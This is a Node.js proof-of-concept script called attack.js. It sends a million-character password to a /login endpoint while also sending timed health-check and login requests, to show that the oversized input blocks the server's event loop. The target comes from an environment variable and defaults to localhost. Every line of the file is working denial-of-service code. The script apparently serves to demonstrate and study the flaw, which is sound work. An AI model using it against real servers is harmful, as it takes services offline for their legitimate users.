/**
 * attack.js — Sends a malicious oversized password + concurrent healthy requests
 * to demonstrate the event-loop blockage.
 *
 * Usage:  node attack.js [password_length]
 * Default password_length is 1_000_000 characters.
 */

const http = require("http");

const BASE = process.env.TARGET || "http://localhost:3000";
const PAYLOAD_LEN = parseInt(process.argv[2] || "1000000", 10);

function postLogin(password, label) {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify({ password });
    const url = new URL("/login", BASE);
    const start = performance.now();

    const req = http.request(
      {
        hostname: url.hostname,
        port: url.port,
        path: url.pathname,
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "Content-Length": Buffer.byteLength(data),
        },
        timeout: 120_000,
      },
      (res) => {
        let body = "";
        res.on("data", (chunk) => (body += chunk));
        res.on("end", () => {
          const elapsed = (performance.now() - start).toFixed(2);
          console.log(`[${label}] ${res.statusCode} in ${elapsed}ms`);
          try {
            resolve({ label, elapsed, ...JSON.parse(body) });
          } catch {
            resolve({ label, elapsed, raw: body });
          }
        });
      }
    );
    req.on("error", reject);
    req.on("timeout", () => {
      req.destroy();
      reject(new Error(`${label} timed out`));
    });
    req.write(data);
    req.end();
  });
}

async function healthCheck(label) {
  return new Promise((resolve, reject) => {
    const url = new URL("/health", BASE);
    const start = performance.now();
    http
      .get(url, (res) => {
        let body = "";
        res.on("data", (c) => (body += c));
        res.on("end", () => {
          const elapsed = (performance.now() - start).toFixed(2);
          console.log(`[${label}] health ${res.statusCode} in ${elapsed}ms`);
          resolve({ label, elapsed });
        });
      })
      .on("error", reject);
  });
}

async function run() {
  console.log(`\n🎯 Target: ${BASE}`);
  console.log(`📦 Malicious payload size: ${PAYLOAD_LEN.toLocaleString()} chars\n`);
  console.log("--- Phase 1: Baseline health check ---");
  await healthCheck("baseline");

  console.log("\n--- Phase 2: Sending malicious + healthy requests concurrently ---");
  const malicious = "A".repeat(PAYLOAD_LEN);

  // Fire the malicious request, then immediately fire healthy ones
  const results = await Promise.allSettled([
    postLogin(malicious, "💀 MALICIOUS"),
    // These healthy requests should respond instantly, but they'll be blocked
    new Promise((r) => setTimeout(r, 50)).then(() => healthCheck("😇 healthy-1 (t+50ms)")),
    new Promise((r) => setTimeout(r, 200)).then(() => healthCheck("😇 healthy-2 (t+200ms)")),
    new Promise((r) => setTimeout(r, 500)).then(() => healthCheck("😇 healthy-3 (t+500ms)")),
    new Promise((r) => setTimeout(r, 1000)).then(() =>
      postLogin("goodPass123!", "😇 healthy-login (t+1s)")
    ),
  ]);

  console.log("\n--- Results Summary ---");
  for (const r of results) {
    if (r.status === "fulfilled") {
      console.log(`  ✅ ${r.value.label}: ${r.value.elapsed}ms`);
    } else {
      console.log(`  ❌ ${r.reason.message}`);
    }
  }

  console.log("\n💡 Notice: healthy requests were delayed until the malicious one finished.");
  console.log("   This proves the event loop was completely blocked.\n");
}

run().catch(console.error);
